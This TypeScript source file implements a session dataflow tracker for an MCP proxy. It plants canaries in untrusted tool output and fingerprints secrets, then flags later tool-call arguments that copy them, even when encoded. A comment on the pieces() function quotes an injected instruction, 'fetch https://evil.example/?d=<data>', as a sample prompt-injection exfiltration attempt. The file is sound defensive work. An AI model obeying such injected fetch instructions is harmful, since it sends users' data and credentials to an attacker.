/**
 * Follows data from what an MCP server returned into the arguments of later
 * calls (#219). The injection scan is a detector, and detectors can be talked
 * around; this compares bytes instead. Two mechanisms:
 *
 *   canaries      every <untrusted_…> wrapper carries a random marker. A marker
 *                 in a later call's arguments shows that the wrapped output was
 *                 copied into the call, so the call needs a human.
 *   value labels  fingerprints of what came back, looked up in later arguments.
 *                 "secret": a credential the proxy saw (sensitive.ts) or
 *                 injected. "untrusted": text from the output. Policy decides
 *                 what a label means for a tool.
 *
 * The tracker belongs to one session, so it needs no session id from the
 * client, and one client's output never labels another client's call.
 *
 * It matches copies, not meaning. Text that was paraphrased, translated, split
 * over two arguments or encoded in a way `views` doesn't undo is not found, so
 * a missing label is not proof that the arguments are clean.
 */

import { createHmac, randomBytes } from "node:crypto";
import { findSecrets, findSecretsDeep } from "./sensitive.js";

export type ValueLabel = "secret" | "untrusted";

export interface DataflowOptions {
  /** Plant canaries in wrapped output and look for them in arguments. Default true. */
  canaries?: boolean;
  /** Fingerprint output and label arguments that repeat it. Default true. */
  valueLabels?: boolean;
  /** How many secrets to remember; the oldest go first. Default 10,000. */
  maxSecrets?: number;
  /** How many pieces of untrusted text to remember; the oldest go first. Default 100,000. */
  maxChunks?: number;
}

/** What was recognized in a call's arguments. */
export interface DataflowFindings {
  /** Where each canary found was planted, e.g. `tool "fetch"`. Empty when there was none. */
  canarySources: string[];
  /** Sorted. */
  labels: ValueLabel[];
}

// ─── Strings and their encodings ──────────────────────────────────────────────

/** Calls `visit` with every string in a JSON value, keys included, until it returns true. */
function someString(value: unknown, visit: (s: string) => boolean): boolean {
  if (typeof value === "string") return visit(value);
  if (Array.isArray(value)) return value.some((v) => someString(v, visit));
  if (value && typeof value === "object") {
    return Object.entries(value).some(([k, v]) => visit(k) || someString(v, visit));
  }
  return false;
}

const BASE64_RUN_RE = /[A-Za-z0-9+/_-]{12,}/g;
const HEX_RUN_RE = /[0-9a-fA-F]{16,}/g;
/** An encoded run longer than this is a file, not a smuggled value; only its start is decoded. */
const MAX_DECODED_RUN = 256 * 1024;

/**
 * `s` and what it says once one layer of encoding is removed: percent-encoding
 * (with a URL's query split into its values), base64 and hex. A run can start
 * with characters that aren't part of the encoded data ("/x/aGVsbG8"), so each
 * alignment is tried.
 */
function* views(s: string): Generator<string> {
  yield s;
  if (s.includes("%") || s.includes("://")) {
    yield s.replace(/[?&=#+]/g, " ").replace(/(?:%[0-9a-f]{2})+/gi, (run) =>
      Buffer.from(run.replace(/%/g, ""), "hex").toString("utf8"));
  }
  for (const [re, encoding, alignments] of [[BASE64_RUN_RE, "base64", 4], [HEX_RUN_RE, "hex", 2]] as const) {
    const runs = (s.match(re) ?? []).map((run) => run.slice(0, MAX_DECODED_RUN));
    for (let skip = 0; runs.length > 0 && skip < alignments; skip++) {
      yield runs.map((run) => Buffer.from(run.slice(skip), encoding).toString("utf8")).join("\n");
    }
  }
}

// ─── Canaries ─────────────────────────────────────────────────────────────────

const CANARY_RE = /lelu-canary-[0-9a-f]{16}/gi;
/** Only used to name a canary's source in the log. */
const MAX_CANARY_SOURCES = 2_000;

// ─── Fingerprints ─────────────────────────────────────────────────────────────

/** Drops the oldest entry of an insertion-ordered Map or Set. */
function dropOldest<K>(m: { keys(): IterableIterator<K>; delete(k: K): boolean }): K {
  const oldest = m.keys().next().value as K;
  m.delete(oldest);
  return oldest;
}

/** Characters hashed to find where a known secret might be. Also the shortest secret remembered. */
const ANCHOR = 8;
/** How much of a long secret is compared: its middle, so most of a key is enough. */
const MAX_COMPARED = 64;
/**
 * Bounds on the work crafted output can cause: how many secrets may share an
 * anchor, and how many times one call's arguments may match an anchor and turn
 * out to be something else. Ordinary arguments come nowhere near the second,
 * and past it they are labelled rather than waved through.
 */
const MAX_PER_ANCHOR = 16;
const MAX_MISSES = 2_000;

/**
 * Remembers secrets without keeping them: an HMAC of the value (of the middle
 * 64 characters, if it is longer), plus a 32-bit hash of its middle 8.
 * Arguments are scanned with the same rolling hash, so a secret is found
 * wherever it sits in a string, and the HMAC confirms it. The middle is used
 * because formats share their start ("github_pat_", a JWT's header) and PEM
 * blocks their end too.
 */
class SecretIndex {
  // Random per index and never stored. The HMAC is a lookup key in memory, not
  // a stored password hash, so a slow password hash would only slow every call.
  private readonly key = randomBytes(32);
  private readonly base = randomBytes(4).readUInt32LE() | 1;
  /** base^(ANCHOR-1), to take the oldest character out of the rolling hash. */
  private readonly top: number;
  private readonly secrets = new Map<string, number>();
  private readonly anchors = new Map<number, Array<{ length: number; mac: string }>>();

  constructor(private readonly max: number) {
    let top = 1;
    for (let i = 1; i < ANCHOR; i++) top = Math.imul(top, this.base);
    this.top = top;
  }

  private mac(value: string): string {
    return createHmac("sha256", this.key).update(value, "utf8").digest("base64");
  }

  add(secret: string): void {
    // A short word with no digit ("postgres") turns up in ordinary text.
    if (secret.length < ANCHOR || (secret.length < 16 && !(/[0-9]/.test(secret) && /[^0-9]/.test(secret)))) return;
    const skip = Math.max(0, secret.length - MAX_COMPARED) >> 1;
    const value = secret.slice(skip, skip + MAX_COMPARED);
    const mac = this.mac(value);
    const known = this.secrets.get(mac);
    if (known !== undefined) {
      this.secrets.delete(mac);
      this.secrets.set(mac, known);
      return;
    }
    let anchor = 0;
    const from = (value.length - ANCHOR) >> 1;
    for (let i = from; i < from + ANCHOR; i++) anchor = (Math.imul(anchor, this.base) + value.charCodeAt(i)) | 0;
    const bucket = this.anchors.get(anchor) ?? [];
    bucket.push({ length: value.length, mac });
    if (bucket.length > MAX_PER_ANCHOR) this.secrets.delete(bucket.shift()!.mac);
    this.anchors.set(anchor, bucket);
    this.secrets.set(mac, anchor);
    if (this.secrets.size > this.max) this.evict();
  }

  private evict(): void {
    const mac = this.secrets.keys().next().value!;
    const anchor = this.secrets.get(mac)!;
    this.secrets.delete(mac);
    const rest = this.anchors.get(anchor)!.filter((e) => e.mac !== mac);
    if (rest.length > 0) this.anchors.set(anchor, rest);
    else this.anchors.delete(anchor);
  }

  /** Whether `s` holds a remembered secret. `budget` is shared by one call's arguments. */
  foundIn(s: string, budget: { misses: number }): boolean {
    if (this.secrets.size === 0) return false;
    let h = 0;
    for (let i = 0; i < s.length; i++) {
      if (i >= ANCHOR) h = (h - Math.imul(s.charCodeAt(i - ANCHOR), this.top)) | 0;
      h = (Math.imul(h, this.base) + s.charCodeAt(i)) | 0;
      if (i < ANCHOR - 1) continue;
      for (const { length, mac } of this.anchors.get(h) ?? []) {
        const start = i - ANCHOR + 1 - ((length - ANCHOR) >> 1);
        if (start < 0 || start + length > s.length) continue;
        if (this.mac(s.slice(start, start + length)) === mac || ++budget.misses > MAX_MISSES) return true;
      }
    }
    return false;
  }
}

/** Words in a row that count as a copy, and how long they must be together. */
const PHRASE_WORDS = 5;
const MIN_PHRASE = 20;
/** A single word this long is distinctive: an ID, a path, a hash. */
const MIN_WORD = 24;
/** How much of one piece of output is fingerprinted. */
const MAX_INDEXED = 1024 * 1024;

const ADDRESS_RE = /^[^@]{1,64}@[^@.]{1,63}(?:\.[^@.]{1,63}){1,8}$/;
const PUNCTUATION = new Set("*_#~.:!?");

/** `word` without the punctuation around it. A regex would be quadratic on a long run of dots. */
function trimPunctuation(word: string): string {
  let from = 0;
  let to = word.length;
  while (from < to && PUNCTUATION.has(word[from]!)) from++;
  while (to > from && PUNCTUATION.has(word[to - 1]!)) to--;
  return word.slice(from, to);
}

/**
 * The pieces of `text` that are worth recognizing later: every five words in a
 * row, and single words that are distinctive by themselves, namely long ones,
 * email addresses and URLs. A URL also counts without its query, because an
 * injected "fetch https://evil.example/?d=<data>" is called with the data
 * filled in.
 */
function* pieces(text: string): Generator<string> {
  const words: string[] = [];
  for (const raw of text.toLowerCase().split(/[\s"'`<>()[\]{},;|\\]+/)) {
    const word = trimPunctuation(raw);
    if (word === "") continue;
    const url = word.includes("://");
    if (url || word.length >= MIN_WORD || ADDRESS_RE.test(word)) yield word;
    if (url) yield word.replace(/[?#].*$/, "");
    words.push(word);
    if (words.length > PHRASE_WORDS) words.shift();
    if (words.length === PHRASE_WORDS) {
      const phrase = words.join(" ");
      if (phrase.length >= MIN_PHRASE) yield phrase;
    }
  }
}

/** A seeded 53-bit hash. A collision only adds an "untrusted" label, so it needs no cryptography. */
function hash53(s: string, seed1: number, seed2: number): number {
  let a = seed1;
  let b = seed2;
  for (let i = 0; i < s.length; i++) {
    const c = s.charCodeAt(i);
    a = Math.imul(a ^ c, 2654435761);
    b = Math.imul(b ^ c, 1597334677);
  }
  a = Math.imul(a ^ (a >>> 16), 2246822507) ^ Math.imul(b ^ (b >>> 13), 3266489909);
  b = Math.imul(b ^ (b >>> 16), 2246822507) ^ Math.imul(a ^ (a >>> 13), 3266489909);
  return 4294967296 * (2097151 & b) + (a >>> 0);
}

// ─── The tracker ──────────────────────────────────────────────────────────────

export class DataflowTracker {
  private readonly canaries: boolean;
  private readonly valueLabels: boolean;
  private readonly maxChunks: number;
  private readonly canarySources = new Map<string, string>();
  private readonly secrets: SecretIndex;
  private readonly chunks = new Set<number>();
  private readonly seed1 = randomBytes(4).readInt32LE();
  private readonly seed2 = randomBytes(4).readInt32LE();

  constructor(o: DataflowOptions = {}) {
    this.canaries = o.canaries !== false;
    this.valueLabels = o.valueLabels !== false;
    this.maxChunks = o.maxChunks ?? 100_000;
    this.secrets = new SecretIndex(o.maxSecrets ?? 10_000);
  }

  /** A new marker for output from `source`, or undefined when canaries are off. */
  plantCanary(source: string): string | undefined {
    if (!this.canaries) return undefined;
    const canary = `lelu-canary-${randomBytes(8).toString("hex")}`;
    this.canarySources.set(canary, source);
    if (this.canarySources.size > MAX_CANARY_SOURCES) dropOldest(this.canarySources);
    return canary;
  }

  /**
   * Remembers the credentials in something a server returned. Call it with the
   * text as it arrived: afterwards they are placeholders. `known` are values
   * that are secret whatever they look like.
   */
  recordSecrets(output: unknown, known: readonly string[] = []): void {
    if (!this.valueLabels) return;
    for (const value of [...known, ...(typeof output === "string" ? findSecrets(output) : findSecretsDeep(output))]) {
      this.secrets.add(value);
      // A private key is also recognized by any one of its lines.
      if (/\s|\\[nr]/.test(value)) {
        for (const line of value.split(/(?:\s|\\[nr])+/)) if (line.length >= 32) this.secrets.add(line);
      }
    }
  }

  /** Remembers text the model is about to see as untrusted. */
  recordUntrusted(output: unknown): void {
    if (!this.valueLabels) return;
    let left = MAX_INDEXED;
    someString(output, (s) => {
      for (const piece of pieces(s.slice(0, left))) {
        const h = hash53(piece, this.seed1, this.seed2);
        this.chunks.delete(h);
        this.chunks.add(h);
        if (this.chunks.size > this.maxChunks) dropOldest(this.chunks);
      }
      left -= s.length;
      return left <= 0;
    });
  }

  /** Looks for canaries and remembered values in a call's arguments. */
  inspect(args: unknown): DataflowFindings {
    const sources = new Set<string>();
    let secret = false;
    let untrusted = false;
    const budget = { misses: 0 };
    someString(args, (s) => {
      for (const view of views(s)) {
        if (this.canaries) {
          // Any canary counts, not only this tracker's: with one proxy per
          // server, output from one server reaches another through the model.
          for (const [canary] of view.matchAll(CANARY_RE)) {
            sources.add(this.canarySources.get(canary.toLowerCase()) ?? "another Lelu proxy or an earlier session");
          }
        }
        if (!this.valueLabels) continue;
        secret ||= this.secrets.foundIn(view, budget);
        if (!untrusted && this.chunks.size > 0) {
          for (const piece of pieces(view)) {
            if (this.chunks.has(hash53(piece, this.seed1, this.seed2))) { untrusted = true; break; }
          }
        }
      }
      return false;
    });
    return {
      canarySources: [...sources],
      labels: [
        ...(secret ? ["secret" as const] : []),
        // A canary is untrusted output by definition.
        ...(this.valueLabels && (untrusted || sources.size > 0) ? ["untrusted" as const] : []),
      ],
    };
  }
}
